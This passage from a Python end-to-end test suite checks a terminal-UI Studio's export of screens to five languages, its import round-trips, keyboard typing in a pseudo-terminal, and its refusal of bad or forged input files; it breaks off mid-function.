BUILDERS = {'c': build_c, 'rust': build_rust, 'go': build_go, 'python': build_python, 'typescript': build_typescript}


def export_language(work, source, language):
    """Export the Operations sample and a screen made by a script, build the program in one language, run it
    headless for EXPORT_SECONDS and require its frame to be the Studio's own, cell for cell."""
    root = os.path.abspath(os.path.join(source, '..', '..', '..'))
    expect(PREFIX, 'run.py needs --prefix (the installed SDK) for the export tests')
    # The screen made by hand: placed with the shelf and saved by a scripted session.
    session = subprocess.run([STUDIO, '--size', '170x50', '--script', os.path.join(source, 'export.script')],
                             cwd=work, env=ENV, capture_output=True, text=True, timeout=patient(600))
    expect(session.returncode == 0, f'the scripted session failed:\n{session.stdout}{session.stderr}')
    made = os.path.join(library(work), 'untitled.nocturne.json')
    if not os.path.exists(made):
        made = os.path.join(work, 'untitled.nocturne.json')
    expect(os.path.exists(made), 'the scripted session saved nothing')
    with open(made) as f:
        ops = [e['op'] for e in json.load(f)['elements']]
    expect(sorted(ops) == ['content', 'panel-mesh', 'prompt', 'shade'], f'the scripted screen holds {ops}')
    projects = {'operations': ['--sample', 'operations'], 'made': [made]}
    for name, args in projects.items():
        target = os.path.join(work, f'{name}-{language}')
        step([STUDIO] + args + ['--export', target], work, ENV, f'{name}: export')
        studio_cells = os.path.join(work, f'{name}-studio.cells')
        if not os.path.exists(studio_cells):
            step([STUDIO] + args + ['--scene-dump', studio_cells, '--scene-seconds', str(EXPORT_SECONDS)], work, ENV, f'{name}: Studio frame')
            early = os.path.join(work, f'{name}-studio-early.cells')
            step([STUDIO] + args + ['--scene-dump', early, '--scene-seconds', '0.5'], work, ENV, f'{name}: Studio early frame')
            want, drawn = dump_cells(studio_cells)
            columns = max(int(line.split()[0]) for line in want) + 1
            expect(drawn >= columns, f'{name}: the Studio frame draws only {drawn} cells')
            expect(dump_cells(early)[0] != want, f'{name}: the Studio frame does not change between 0.5 and {EXPORT_SECONDS} s')
        command, env = BUILDERS[language](root, target, dict(ENV))
        env = env or ENV
        got = os.path.join(work, f'{name}-{language}.cells')
        step(command + ['--seconds', str(EXPORT_SECONDS), '--fps', '30', '--dump', got], target, env, f'{name}: the {language} program', 900)
        want_lines, _ = dump_cells(studio_cells)
        got_lines, drawn = dump_cells(got)
        if got_lines != want_lines:
            diff = [(a, b) for a, b in zip(want_lines, got_lines) if a != b]
            raise Failure(f'{name}: the {language} frame differs from the Studio in {len(diff) + abs(len(want_lines) - len(got_lines))} '
                          f'cells; first: Studio {diff[0][0] if diff else "-"} / {language} {diff[0][1] if diff else "-"}')
        # Bad input is refused, not guessed at.
        bad = subprocess.run(command + ['--fps', '0', '--dump', got + '.bad'], cwd=target, env=env, capture_output=True, text=True, timeout=patient(300))
        expect(bad.returncode == 2 and not os.path.exists(got + '.bad'), f'{name}: the {language} program took --fps 0 ({bad.returncode})')
        bad = subprocess.run(command + ['--frobnicate'], cwd=target, env=env, capture_output=True, text=True, timeout=patient(300))
        expect(bad.returncode == 2, f'{name}: the {language} program took an unknown option ({bad.returncode})')
        print(f'  {name}: {language} frame at {EXPORT_SECONDS} s identical to the Studio\'s ({len(got_lines)} cells, {drawn} with a glyph)')
    # The same program in a terminal: what is typed arrives, once.
    target = os.path.join(work, f'typing-{language}')
    step([STUDIO, typing_project(work), '--export', target], work, ENV, 'typing: export')
    command, env = BUILDERS[language](root, target, dict(ENV))
    type_into(command, target, env or ENV, f'the {language} program')
    print(f'  typing: the {language} program in a terminal shows what was typed, each letter once, in both kinds of field')


# ---- typing into a program ----------------------------------------------------

# Two fields that take text: an ordinary one, which types from a key's text, and one with editing modes, which types
# from the key itself. A program that passes both on types every letter of the second twice; one that keeps every key
# to itself types nothing in the first.
TYPING = {
    'schema': 'nocturne.project.v2', 'name': 'Typing', 'viewport': {'columns': 44, 'rows': 7}, 'background': '#101820',
    'story': 0, 'seconds': 4, 'note': '', 'sources': [], 'commands': [],
    'elements': [
        {'id': 'plain', 'op': 'prompt', 'x': 2, 'y': 1, 'width': 40, 'height': 1,
         'fields': {'focusable': True, 'hitTestable': True, 'textInk': {'color': '#e8e0d0', 'alpha': 1}}},
        {'id': 'modes', 'op': 'prompt', 'x': 2, 'y': 4, 'width': 40, 'height': 1,
         'fields': {'focusable': True, 'hitTestable': True, 'textInk': {'color': '#e8e0d0', 'alpha': 1},
                    'modal': {'modes': [{'label': '', 'inserts': True, 'bindings': [
                        {'key': 'backspace', 'action': 'command', 'value': 'delete-backward'}]}]}}},
    ],
}
TYPED = (('zq jx', 1), ('wvk \u00e9y', 4))    # the words, and the row of the field each goes into


def typing_project(work):
    path = os.path.join(work, 'typing.nocturne.json')
    with open(path, 'w') as f:
        json.dump(TYPING, f)
    return path


def terminal_rows(data, columns, rows):
    """The screen a terminal shows after these bytes: the few sequences the presenter writes, and no others."""
    import re
    shown = [[' '] * columns for _ in range(rows)]
    x = y = 0
    text_out = data.decode('utf-8', 'replace')
    at = 0
    while at < len(text_out):
        c = text_out[at]
        if c == '\x1b':
            found = re.compile(r'\x1b\[([0-9;?]*)([A-Za-z])|\x1b[\]P_^].*?(?:\x1b\\|\x07)|\x1b[=>78]', re.S).match(text_out, at)
            if not found:
                break                                    # cut off in the middle of a sequence
            at = found.end()
            numbers, final = found.group(1) or '', found.group(2)
            if final in ('H', 'f'):
                row, _, column = numbers.partition(';')
                y, x = int(row or 1) - 1, int(column or 1) - 1
            elif final == 'J':
                shown = [[' '] * columns for _ in range(rows)]
            elif final in ('A', 'B', 'C', 'D', 'G', 'K', 'X', 'b', 'd'):
                raise Failure(f'the presenter wrote ESC [ {numbers}{final}, which this test does not read')
            continue
        at += 1
        if c >= ' ':
            if 0 <= y < rows and 0 <= x < columns:
                shown[y][x] = c
            x += 1
    return [''.join(row) for row in shown]


def type_into(command, cwd, env, name):
    """Run a program in a terminal of its screen's size, type into both fields, and read what it shows."""
    import fcntl
    import pty
    import select
    import signal
    import struct
    import termios
    import time
    columns, rows = TYPING['viewport']['columns'], TYPING['viewport']['rows']
    master, slave = pty.openpty()
    fcntl.ioctl(slave, termios.TIOCSWINSZ, struct.pack('HHHH', rows, columns, 0, 0))
    env = dict(env, TERM='xterm-256color', COLORTERM='truecolor', LC_ALL='C.UTF-8')
    env.pop('NOCTURNE_APP_CHECK', None)
    process = subprocess.Popen(command, cwd=cwd, env=env, stdin=slave, stdout=slave, stderr=subprocess.PIPE, start_new_session=True)
    os.close(slave)
    data = bytearray()

    def until(ready, seconds, why):
        end = time.monotonic() + patient(seconds)
        while True:
            if select.select([master], [], [], 0.05)[0]:
                try:
                    data.extend(os.read(master, 65536))
                except OSError:
                    pass
            shown = terminal_rows(bytes(data), columns, rows)
            if ready(shown):
                return shown
            if process.poll() is not None or time.monotonic() > end:
                for_error = process.stderr.read().decode('utf-8', 'replace')[-600:] if process.poll() is not None else ''
                raise Failure(f'{name}: {why}; the screen is:\n' + '\n'.join(shown) + f'\n{for_error}')

    try:
        # Typing starts after the first picture, its background's colour: a program gives its screen the keyboard once
        # that is drawn, and a sanitized one on a busy machine takes longer than any pause chosen here.
        until(lambda shown: b'48;2;' in data.partition(b'\x1b[?1049h')[2], 60, 'the program drew nothing')
        for words, row in TYPED:
            os.write(master, b'\t')
            time.sleep(0.3)
            for letter in words:
                os.write(master, letter.encode())
                time.sleep(0.05)
            # What is wanted, or twice as much as was typed, whichever comes; then a moment for anything late.
            until(lambda shown: len(shown[row].replace(' ', '')) >= len(words.replace(' ', '')), 20,
                  f'typing "{words}" showed nothing in its field')
            settled = time.monotonic()
            shown = until(lambda shown: time.monotonic() - settled > 0.5, 20, 'the program stopped')
            expect(shown[row].strip() == words, f'{name}: typed "{words}", and the field shows "{shown[row].strip()}"')
    finally:
        if process.poll() is None:
            os.killpg(process.pid, signal.SIGTERM)
            try:
                process.wait(timeout=10)
            except subprocess.TimeoutExpired:
                process.kill()
                process.wait()
        process.stderr.close()
        os.close(master)


def typed_once(work, source):
    """The Studio's own try-it mode: each letter typed into the screen arrives once, in both kinds of field."""
    project = typing_project(work)
    script = os.path.join(work, 'typed.script')
    with open(script, 'w') as f:
        f.write('wait 400\nkey tab\nwait 300\n')
        for k, (words, _) in enumerate(TYPED):
            f.write(f'key tab\nwait 200\ntext {words}\nwait 400\ndump typed-{k}.cells\n')
    studio(work, [project, '--size', '170x50', '--script', script], 'typing in the Studio')
    for k, (words, _) in enumerate(TYPED):
        shown = screen(cells(os.path.join(work, f'typed-{k}.cells')))
        expect(words in shown, f'typed "{words}" into the screen being tried out, and it is not there:\n{shown}')


# ---- importing programs -----------------------------------------------------

MAINS = {'c': 'c/main.c', 'rust': 'rust/src/main.rs', 'go': 'go/main.go', 'python': 'python/main.py', 'typescript': 'typescript/main.ts'}
IMPORT_TIMES = ('0.5', '2.5')
# Two Gallery screens whose feeds draw the same cells on every run (tidewatch and departures read the machine's
# clock and load, so two runs of the same screen differ).
IMPORT_EXAMPLES = ['signal', 'radio']


def studio(work, args, what, expect_ok=True):
    run = subprocess.run([STUDIO] + args, cwd=work, env=ENV, capture_output=True, text=True, timeout=patient(600))
    if expect_ok:
        expect(run.returncode == 0, f'{what}: the Studio exited with {run.returncode}:\n{run.stdout}{run.stderr}')
    return run


def tree_differences(a, b):
    """Files that are not the same in two directories, by relative path."""
    found = []
    names = set()
    for root, _, files in os.walk(a):
        names |= {os.path.relpath(os.path.join(root, f), a) for f in files}
    for root, _, files in os.walk(b):
        names |= {os.path.relpath(os.path.join(root, f), b) for f in files}
    for name in sorted(names):
        x, y = os.path.join(a, name), os.path.join(b, name)
        if not (os.path.exists(x) and os.path.exists(y)):
            found.append(name)
            continue
        with open(x, 'rb') as f, open(y, 'rb') as g:
            if f.read() != g.read():
                found.append(name)
    return found


def made_screen(work, source):
    """The screen made by hand in a scripted session (export.script), saved; its path."""
    session = subprocess.run([STUDIO, '--size', '170x50', '--script', os.path.join(source, 'export.script')],
                             cwd=work, env=ENV, capture_output=True, text=True, timeout=patient(600))
    expect(session.returncode == 0, f'the scripted session failed:\n{session.stdout}{session.stderr}')
    made = os.path.join(library(work), 'untitled.nocturne.json')
    expect(os.path.exists(made), 'the scripted session saved nothing')
    return made


def without_carry(text):
    """A program with the project it carries in its comments taken out."""
    out, inside = [], False
    for line in text.split('\n'):
        if 'The Studio project this program was made from' in line:
            inside = True
        if not inside:
            out.append(line)
        elif 'nocturne-project-base64 end' in line:
            inside = False
    return '\n'.join(out)


def taken_as_said(report, name, main):
    """A carried project's note, colour story and timeline length are taken, and the report says each."""
    expect('colour story' in report and 'timeline length' in report and ', taken' in report,
           f'{name}: {main}: the report does not say what was taken from the carried project:\n{report}')


def import_roundtrip(work, source):
    """Part one of importing: for the six samples, a screen made by a scripted session and two Gallery screens, the
    program exported in each language imports to the same project. The Studio's frame of the imported project is the
    original's, cell for cell, at two times, and exporting it again writes the same files, byte for byte; the report
    says the note, colour story and timeline length were taken. A Gallery screen's feed is not taken from a program: its project file
    carries it, opened directly. With the project the program carries taken out, a sample still imports to the same
    frames from its scene commands, and an edited literal is shown and reported."""
    made = made_screen(work, source)
    projects = [(name, ['--sample', name]) for name in SAMPLES] + [('made', [made])] + [(name, ['--sample', name]) for name in IMPORT_EXAMPLES]
    compared = exports = 0
    for name, args in projects:
        out = os.path.join(work, name)
        studio(work, args + ['--export', out], f'{name}: export')
        frames = {}
        for t in IMPORT_TIMES:
            path = os.path.join(work, f'{name}-{t}.cells')
            studio(work, args + ['--scene-dump', path, '--scene-seconds', t], f'{name}: frame')
            with open(path) as f:
                frames[t] = f.read()
        expect(frames[IMPORT_TIMES[0]] != frames[IMPORT_TIMES[1]], f'{name}: the frame does not change between {" and ".join(IMPORT_TIMES)} s')
        example = name in IMPORT_EXAMPLES
        for language, main in MAINS.items():
            program = os.path.join(out, main)
            for t in IMPORT_TIMES:
                got = os.path.join(work, f'{name}-{language}-{t}.cells')
                run = studio(work, ['--import', program, '--scene-dump', got, '--scene-seconds', t], f'{name}: import {main}')
                expect('opened as it was made' in run.stdout, f'{name}: {main} did not open as the project it carries:\n{run.stdout}')
                if example:
                    expect(f'the Gallery feed `{name}`' in run.stdout and 'left out' in run.stdout, f'{name}: {main}: the feed was not said to be left out')
                    continue
                with open(got) as f:
                    expect(f.read() == frames[t], f'{name}: the frame of {main} imported differs from the original at {t} s')
                compared += 1
            again = os.path.join(work, f'{name}-{language}-again')
            run = studio(work, ['--import', program, '--export', again], f'{name}: import and export {main}')
            if not example:
                different = tree_differences(out, again)
                expect(not different, f'{name}: exporting {main} imported writes different files: {different}')
                taken_as_said(run.stdout, name, main)
                exports += 1
        if example:
            # The feed comes back with the project file, opened as it is.
            for t in IMPORT_TIMES:
                got = os.path.join(work, f'{name}-project-{t}.cells')
                studio(work, [os.path.join(out, 'project.json'), '--scene-dump', got, '--scene-seconds', t], f'{name}: project.json')
                with open(got) as f:
                    expect(f.read() == frames[t], f'{name}: its project.json, opened, draws another frame at {t} s')
                compared += 1
            again = os.path.join(work, f'{name}-project-again')
            studio(work, [os.path.join(out, 'project.json'), '--export', again], f'{name}: project.json export')
            different = tree_differences(out, again)
            expect(not different, f'{name}: exporting its project.json writes different files: {different}')
            exports += 1
            print(f'  {name}: five programs open without the feed and say so; its project.json draws its frames and exports the same files')
        else:
            print(f'  {name}: five programs import to its frames at {" and ".join(IMPORT_TIMES)} s and export the same files again')
        if name in SAMPLES:
            # Without the carried project: read from the scene commands, the same frames.
            language = list(MAINS)[SAMPLES.index(name) % len(MAINS)]
            main = MAINS[language]
            with open(os.path.join(out, main)) as f:
                bare = without_carry(f.read())
            expect('nocturne-project-base64' not in bare, f'{name}: the carried project was not taken out of {main}')
            path = os.path.join(work, f'{name}-bare-{os.path.basename(main)}')
            with open(path, 'w') as f:
                f.write(bare)
            for t in IMPORT_TIMES:
                got = os.path.join(work, f'{name}-bare-{t}.cells')
                run = studio(work, ['--import', path, '--scene-dump', got, '--scene-seconds', t], f'{name}: import {main} without its project')
                expect('opened as it was made' not in run.stdout, f'{name}: a program without its project says it opened as made')
                with open(got) as f:
                    expect(f.read() == frames[t], f'{name}: {main} without its project imports to a different frame at {t} s')
            print(f'    and {language} without the project it carries: the same frames, from its {run.stdout.split(" scene commands")[0].split(": ")[-1]} scene commands')
    # An edited literal: the change is shown, and the report says the project no longer matches.
    for language in ('go', 'python'):
        main = MAINS[language]
        with open(os.path.join(work, 'logs', main)) as f:
            text = f.read()
        expect(text.count('L O G S') == 1, f'logs: {main} does not hold the title once')
        path = os.path.join(work, f'edited-{os.path.basename(main)}')
        with open(path, 'w') as f:
            f.write(text.replace('L O G S', 'L O G X'))
        got = os.path.join(work, f'edited-{language}.cells')
        run = studio(work, ['--import', path, '--scene-dump', got, '--scene-seconds', '2.5'], f'logs: edited {main}')
        expect('does not match its scene' in run.stdout, f'edited {main}: the report does not say the project no longer matches:\n{run.stdout}')
        expect('L O G X' in screen(cells(got)), f'edited {main}: the edit is not on the screen')
    print(f'  {compared} imported frames identical to the originals, {exports} exports of imported programs identical to the first')


def fixtures(source):
    """The programs written by hand for the SDK's import test (tests/fixtures/import)."""
    return os.path.abspath(os.path.join(source, '..', '..', '..', 'tests', 'fixtures', 'import'))


PLACE_TS = '''// A screen made of components from the Studio's packs, placed by name.
import { Scene } from "@arf-io/nocturne-sdk";

const scene: Scene = await Scene.create();
scene.command('{"op":"box","id":"page","kind":"column"}');
scene.command('{"op":"place","pack":"interaction","component":"arm-button","id":"arm","parent":"page","palette":"tidal"}');
scene.command(`{"op":"place","pack":"interaction","component":"checkbox-meter","id":"meter","parent":"page","palette":"tidal"}`);
'''

DOCUMENT_RS = '''//! A whole scene document in one raw string.
const DOC: &str = r##"{"size": [60, 12], "steps": [
  {"op": "box", "id": "root", "kind": "column"},
  {"op": "label", "id": "a", "parent": "root", "text": "From a document", "foreground": "#e8e0d0"},
  [{"op": "label", "id": "b", "parent": "root", "text": "in a transaction", "foreground": "#e8e0d0"}]
]}"##;

fn main() {
    let _ = DOC;
}
'''

# Each refusal: the file, its text, and what the Studio must say.
REFUSALS = [
    ('notes.txt', '{"op":"label","id":"a"}\n', 'not a C, Rust, Go, Python or TypeScript source'),
    ('plain.py', 'print("hello")\n', 'no scene commands and no Nocturne calls found'),
    ('bad.rs', 'fn main() {}\nconst S: &str = r#"{"op":"label","id":"a",}"#;\n', 'line 2: a scene command that is not valid JSON'),
    ('refused.go', 'package main\n\nconst s = `{"op":"label","id":"a","colour":"#ffffff"}`\n', 'line 3: the scene refuses this command: $.colour'),
    ('binary.c', 'int x;\n\0\1\2', 'not text: a NUL byte at line 2'),
    ('typed.c', 'int main(void) { nt_label_mount(0, 0); return 0; }\n', 'no scene commands found; it makes its screen with 1 typed call'),
    ('big.ts', None, 'the import reads files up to 16 MiB'),
]


def write_refusals(work):
    for name, body, _ in REFUSALS:
        with open(os.path.join(work, name), 'wb') as f:
            f.write(body.encode() if body is not None else b'// ' + b'x' * (16 * 1024 * 1024 - 2) + b'\n')


def import_sources(work, source):
    """Part two: programs written by hand that send scene commands import, in five languages, with what was computed
    listed by line; a whole document in one literal and components placed from a pack import; every refusal says
    why, and a refused file pasted into the Studio leaves the open project as it was."""
    here = fixtures(source)
    texts = {}
    for name in ('hello.c', 'hello.rs', 'hello.go', 'hello.py', 'hello.ts'):
        got = os.path.join(work, name + '.cells')
        run = studio(work, ['--import', os.path.join(here, name), '--scene-dump', got, '--scene-seconds', '1'], name)
        s = screen(cells(got))
        texts[name] = s
        for word in ('tide · 12 m', 'Harbour', 'one two'):
            expect(word in s, f'{name}: "{word}" is not on the screen')
        expect(' 1 piece' in run.stdout, f'{name}: not one piece:\n{run.stdout}')
        if name != 'hello.c':
            expect('is computed (from `level`)' in run.stdout or 'is computed (from ``${level}``)' in run.stdout,
                   f'{name}: the computed text is not listed:\n{run.stdout}')
            expect('at …%' in s, f'{name}: the computed text is not shown as …')
        else:
            expect('`level` is set once, on line 23, to 3' in run.stdout and 'at 3%' in s, f'hello.c: the value of level is not taken:\n{run.stdout}')
        # The project it makes: one piece, the page, holding the labels.
        out = os.path.join(work, name + '-export')
        studio(work, ['--import', os.path.join(here, name), '--export', out], f'{name}: export')
        with open(os.path.join(out, 'project.json')) as f:
            doc = json.load(f)
        page = element(doc, 'page')
        ids = [p['id'] for p in page.get('parts', [])]
        expect(page['op'] == 'box' and 'caption' in ids and 'spliced' in ids, f'{name}: the page does not hold the labels: {ids}')
    expect(texts['hello.rs'] == texts['hello.go'] == texts['hello.ts'], 'the Rust, Go and TypeScript programs draw different screens')
    # The programs the SDK's test keeps as an export of this Studio open as the project they carry.
    for main in ('main.c', 'main.rs', 'main.go', 'main.py', 'main.ts'):
        run = studio(work, ['--import', os.path.join(here, 'export', main), '--export', os.path.join(work, 'fixture-' + main)], f'fixture {main}')
        expect('opened as it was made' in run.stdout, f'the fixture {main} does not open as its project:\n{run.stdout}')
    print('  hello.c, .rs, .go, .py and .ts import and draw; Rust, Go and TypeScript draw the same cells')
    # A whole document in one literal: its size, and a transaction inside its steps.
    path = os.path.join(work, 'document.rs')
    with open(path, 'w') as f:
        f.write(DOCUMENT_RS)
    got = os.path.join(work, 'document.cells')
    studio(work, ['--import', path, '--scene-dump', got, '--scene-seconds', '1'], 'document.rs')
    grid = cells(got)
    expect(size(grid) == (60, 12), f'document.rs: the screen is {size(grid)}, not the document\'s 60 x 12')
    expect('From a document' in screen(grid) and 'in a transaction' in screen(grid), 'document.rs: the document is not drawn')
    # Components placed from a pack: their parts, their rules, the same cells as the place op draws.
    path = os.path.join(work, 'place.ts')
    with open(path, 'w') as f:
        f.write(PLACE_TS)
    out = os.path.join(work, 'place-export')
    studio(work, ['--import', path, '--export', out], 'place.ts')
    with open(os.path.join(out, 'project.json')) as f:
        page = element(json.load(f), 'page')
    rules = (page.get('data') or {}).get('rules', [])
    expect(len(rules) == 3, f'place.ts: the components did not bring their 3 rules: {rules}')
    expect(any(p['id'] == 'arm' for p in page.get('parts', [])), 'place.ts: the arm button is not a part of the page')
    got = os.path.join(work, 'place.cells')
    studio(work, ['--import', path, '--scene-dump', got, '--scene-seconds', '1'], 'place.ts frame')
    expect('ARM' in screen(cells(got)).upper(), 'place.ts: the arm button is not drawn')
    print(f'  a document in one literal, and two components placed from a pack with their {len(rules)} rules')
    # Typed calls beside commands (part three, partly done): each is named, with the op of the scene it stands for.
    path = os.path.join(work, 'mixed.c')
    with open(path, 'w') as f:
        f.write('static const char page[] = "{\\"op\\":\\"label\\",\\"id\\":\\"a\\",\\"text\\":\\"read\\",\\"foreground\\":\\"#ffffff\\"}";\n'
                'void build(NtTree *tree) {\n    nt_label_mount(tree, 0, 0, 0);\n    nt_box_layout_mount(tree, 0, 0, 0);\n}\n')
    run = studio(work, ['--import', path, '--export', os.path.join(work, 'mixed-export')], 'mixed.c')
    expect('line 3: nt_label_mount stands for the label op; typed calls are not read' in run.stdout and
           'line 4: nt_box_layout_mount stands for the box op' in run.stdout, f'mixed.c: the typed calls are not named:\n{run.stdout}')
    # The signal desk's feed alone writes into elements it does not make. Its first command makes a plot; the scene
    # refuses the others once their computed parts are left out, and each is listed by line.
    run = studio(work, ['--import', os.path.join(source, '..', '..', 'exhibits', 'signal', 'feed.go'), '--export', os.path.join(work, 'feed')], 'feed.go')
    for line in (56, 57, 58, 59):
        expect(f'line {line}: the scene refuses this command with its computed parts left out' in run.stdout, f'feed.go: line {line} is not listed:\n{run.stdout}')
    # Every refusal, from the command line: the reason, and nothing written.
    write_refusals(work)
    for name, _, says in REFUSALS:
        target = os.path.join(work, name + '-out')
        run = studio(work, ['--import', os.path.join(work, name), '--export', target], name, expect_ok=False)
        expect(run.returncode == 1 and says in run.stderr, f'{name}: exit {run.returncode}, said: {run.stderr.strip()}')
        expect(not os.path.exists(target), f'{name}: a refused import wrote files')
        print(f'  refused {name}: {run.stderr.strip().split(": ", 1)[1][:110]}')
    # In the Studio: each refused file pasted (as a terminal pastes a dragged one) changes nothing, and says why.
    original = os.path.join(work, 'logs-project')
    studio(work, ['--sample', 'logs', '--export', original], 'logs export')
    project_file = os.path.join(work, 'open.nocturne.json')
    shutil.copy(os.path.join(original, 'project.json'), project_file)
    lines = ['wait 300']
    for k, (name, _, _) in enumerate(REFUSALS):
        if name == 'notes.txt':
            continue    # not a source name: a paste of it is text, not a file
        lines += [f'paste {os.path.join(work, name)}', 'wait 300', f'dump pasted-{k}.cells']
    lines += ['key s ctrl', 'wait 300']
    script = os.path.join(work, 'paste.script')
    with open(script, 'w') as f:
        f.write('\n'.join(lines) + '\n')
    run = subprocess.run([STUDIO, project_file, '--size', '170x50', '--script', script], cwd=work, env=ENV, capture_output=True, text=True, timeout=patient(600))
    expect(run.returncode == 0, f'the pasting session failed: {run.stderr[-800:]}')
    for k, (name, _, says) in enumerate(REFUSALS):
        if name == 'notes.txt':
            continue
        grid = cells(os.path.join(work, f'pasted-{k}.cells'))
        status = text(grid, size(grid)[1] - 1)
        expect(says[:40] in status, f'pasting {name}: the status says "{status.strip()}", not "{says}"')
    # The Studio saves the file laid out for reading: the same project, read back.
    with open(os.path.join(original, 'project.json')) as a, open(project_file) as b:
        expect(json.load(a) == json.load(b), 'a refused import changed the open project')
    print(f'  {len(REFUSALS) - 1} refused files pasted into the open Logs screen: each said why, and the saved screen is unchanged')


def import_terminal(work, source):
    """Part four, in the terminal: --import FILE opens the Studio on the program; the import sheet (i) takes a path
    and lists what was read; a path pasted as a terminal pastes a dropped file is read; the list stays until the
    project is closed; --import FILE --export DIR turns one language into the other four."""
    here = fixtures(source)
    lines = ['wait 400', 'dump opened.cells', 'key i', 'wait 200', f'text {os.path.join(here, "hello.rs")}', 'key enter', 'wait 400',
             'dump sheet.cells', 'key escape', 'wait 300', 'dump closed.cells', f'paste {os.path.join(here, "hello.ts")}', 'wait 400',
             'dump pasted.cells', 'key /', 'text Label', 'key enter', 'wait 200', 'key escape', 'key escape', 'key i', 'wait 300',
             'dump edited-sheet.cells', 'key escape', 'wait 200', 'key o ctrl', 'wait 300', 'key enter', 'wait 400', 'dump asked.cells', 'key d', 'wait 400',
             'key i', 'wait 300',
             'dump closed-sheet.cells', 'key escape', 'wait 200']
    script = os.path.join(work, 'terminal.script')
    with open(script, 'w') as f:
        f.write('\n'.join(lines) + '\n')
    run = subprocess.run([STUDIO, '--import', os.path.join(here, 'hello.py'), '--size', '170x50', '--script', script],
                         cwd=work, env=ENV, capture_output=True, text=True, timeout=patient(600))
    expect(run.returncode == 0, f'the session failed: {run.stderr[-800:]}')
    def frame(name):
        grid = cells(os.path.join(work, name))
        return screen(grid), text(grid, size(grid)[1] - 1)
    s, status = frame('opened.cells')
    expect('hello.py (Python): 7 scene commands read; 1 piece.' in status and 'Harbour' in s and ' hello ' in text(cells(os.path.join(work, 'opened.cells')), 1),
           f'--import did not open hello.py: {status.strip()}')
    s, status = frame('sheet.cells')
    expect('W H A T   I T   R E A D' in s and 'hello.rs (Rust): 5 scene commands read; 1 piece.' in s and 'line 29: the tabStop of label `level`' in s,
           'the import sheet did not read the typed path or does not list what it read')
    s, _ = frame('closed.cells')
    expect('Harbour' in s and 'W H A T' not in s, 'the stage does not show the program read from the sheet')
    _, status = frame('pasted.cells')
    expect('hello.ts (TypeScript): 5 scene commands read; 1 piece.' in status, f'a pasted path was not read: {status.strip()}')
    s, _ = frame('edited-sheet.cells')
    expect('hello.ts (TypeScript)' in s and 'line 15: the text of label `level` is computed' in s, 'after an edit the import list is gone')
    s, _ = frame('asked.cells')
    expect('U N S A V E D   C H A N G E S' in s and 'Opening a sample puts this screen away.' in s, 'a sample over an edited import was not asked about')
    s, _ = frame('closed-sheet.cells')
    expect('N O T H I N G   I M P O R T E D   Y E T' in s and 'hello.ts' not in s, 'opening another screen did not close the import list')
    print('  --import opened hello.py; the sheet read hello.rs; a pasted hello.ts was read; its list stayed through an edit and went with the project')
    # One language becomes the other four, without opening.
    out = os.path.join(work, 'converted')
    run = studio(work, ['--import', os.path.join(here, 'hello.py'), '--export', out], 'convert hello.py')
    expect('hello.py (Python): 7 scene commands read' in run.stdout and 'exported to' in run.stdout, run.stdout)
    want = os.path.join(work, 'hello-py.cells')
    studio(work, ['--import', os.path.join(here, 'hello.py'), '--scene-dump', want, '--scene-seconds', '1'], 'hello.py frame')
    with open(want) as f:
        original = f.read()
    for language, main in MAINS.items():
        got = os.path.join(work, f'converted-{language}.cells')
        run = studio(work, ['--import', os.path.join(out, main), '--scene-dump', got, '--scene-seconds', '1'], f'converted {main}')
        expect('opened as it was made' in run.stdout, f'{main}: the converted program does not carry the project')
        with open(got) as f:
            expect(f.read() == original, f'the {language} program converted from hello.py draws a different frame')
    print('  hello.py converted to C, Rust, Go and TypeScript (and Python): each imports back to the same frame')


SINGLE = {'c': 'c', 'rust': 'rs', 'go': 'go', 'python': 'py', 'typescript': 'ts'}


def forge_carry(program, change):
    """A program with the project it carries changed: change(text) of the decoded project, written back as base64."""
    import base64
    lines = program.split('\n')
    begin = next(i for i, line in enumerate(lines) if 'nocturne-project-base64 begin' in line)
    end = next(i for i, line in enumerate(lines) if 'nocturne-project-base64 end' in line)
    mark = lines[begin].split(' ')[0]
    text = base64.b64decode(''.join(line[len(mark) + 1:] for line in lines[begin + 1:end])).decode()
    changed = change(text)
    expect(changed != text, 'the carried project was not changed')
    encoded = base64.b64encode(changed.encode()).decode()
    body = [f'{mark} {encoded[k:k + 76]}' for k in range(0, len(encoded), 76)]
    return '\n'.join(lines[:begin + 1] + body + lines[end:])


def import_sharing(work, source):
    """Part five: an imported screen saves to the library, says yes to the Gallery and is prepared for submission
    like any other; export writes each program as one file with its runtime, and each of those imports back to the
    same project, the same frames and the same export."""
    here = fixtures(source)
    lines = ['wait 300', 'key s ctrl', 'wait 300', 'dump shared-question.cells', 'key y', 'wait 300', 'key l ctrl', 'wait 300',
             'key s', 'wait 400', 'dump shared-library.cells', 'key escape', 'wait 200']
    script = os.path.join(work, 'share.script')
    with open(script, 'w') as f:
        f.write('\n'.join(lines) + '\n')
    run = subprocess.run([STUDIO, '--import', os.path.join(here, 'hello.py'), '--size', '170x50', '--script', script],
                         cwd=work, env=ENV, capture_output=True, text=True, timeout=patient(600))
    expect(run.returncode == 0, f'the session failed: {run.stderr[-800:]}')
    expect('May this screen be shown in the public Gallery?' in screen(cells(os.path.join(work, 'shared-question.cells'))),
           'saving the imported screen did not ask about the Gallery')
    doc = project(work, 'hello.nocturne.json')
    expect(doc['name'] == 'hello' and element(doc, 'page')['op'] == 'box', 'the imported screen was not saved to the library')
    messages = git(work, 'log', '--format=%s').strip().split('\n')
    expect('Save hello' in messages and any('Gallery' in m and 'hello' in m for m in messages), f'the library history: {messages}')
    shared = os.path.join(library(work), 'shared', 'hello')
    for name in ('scene.json', 'project.json', 'preview.cells', 'README.md'):
        expect(os.path.exists(os.path.join(shared, name)), f'the submission of the imported screen has no {name}')
    print(f'  hello.py imported, saved to the library and prepared for the Gallery ({", ".join(reversed(messages))})')
    # A program whose carried project was changed by hand: the Gallery answer is the person's own to give, and a story
    # out of range or a name with a slash is not taken from the file.
    logs = os.path.join(work, 'logs-forged')
    studio(work, ['--sample', 'logs', '--export', logs], 'logs: export')
    with open(os.path.join(logs, 'python', 'main.py')) as f:
        program = f.read()
    for what, change, says in (
            ('share', lambda t: t.replace(',"elements":[', ',"gallery":{"share":"yes","answered":"2026-01-01"},"elements":[', 1), 'opened as it was made'),
            ('story', lambda t: re.sub(r'"story":\d+', '"story":100000', t, count=1), 'is not valid (its colour story, 100000, is out of range'),
            ('name', lambda t: t.replace('"name":"Logs"', '"name":"../../x"', 1), 'is not valid (its name holds a slash)')):
        path = os.path.join(work, f'forged-{what}.py')
        with open(path, 'w') as f:
            f.write(forge_carry(program, change))
        if what == 'share':
